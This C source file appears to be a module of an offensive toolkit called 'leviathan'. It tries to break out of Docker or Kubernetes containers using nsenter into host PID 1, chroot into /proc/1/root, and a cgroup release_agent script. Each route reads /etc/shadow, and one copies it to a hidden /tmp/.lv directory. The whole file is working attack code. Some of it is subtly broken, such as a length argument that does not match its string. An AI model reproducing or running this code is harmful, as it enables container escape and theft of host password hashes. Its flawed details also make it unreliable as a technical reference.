/* CONTAINER ESCAPE: PID host mount
 * If /proc/1/ns is accessible, nsenter into host PID namespace */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_pid_host(void) {
#ifdef PAL_OS_LINUX
    /* Check if we can access host PID 1 namespace */
    if (access("/proc/1/ns/pid", F_OK) == 0) {
        /* nsenter into host namespace */
        system("nsenter --target 1 --pid --mount -- /bin/bash -c 'id; cat /etc/shadow' 2>/dev/null");
        /* If that fails, try /proc/1/root */
        system("chroot /proc/1/root /bin/bash 2>/dev/null");
    }
    /* Also check for privileged container */
    int fd = open("/proc/1/cgroup", O_RDONLY);
    if (fd >= 0) {
        char buf[512];
        int n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n > 0) {
            buf[n] = 0;
            if (strstr(buf, "docker") || strstr(buf, "kubepods")) {
                /* In container — try cgroup release_agent escape */
                pal_file_write("/sys/fs/cgroup/release_agent",
                    (const u8*)"/tmp/.lv/escape.sh", 21);
                pal_file_write("/tmp/.lv/escape.sh",
                    (const u8*)"#!/bin/sh\ncat /etc/shadow > /tmp/.lv/shadow\n", 43);
                system("chmod +x /tmp/.lv/escape.sh 2>/dev/null");
                /* Trigger release_agent */
                int rfd = open("/sys/fs/cgroup/cgroup.procs", O_WRONLY);
                if (rfd >= 0) { write(rfd, "0", 1); close(rfd); }
            }
        }
    }
#endif
    g_state.mod_count++;
}
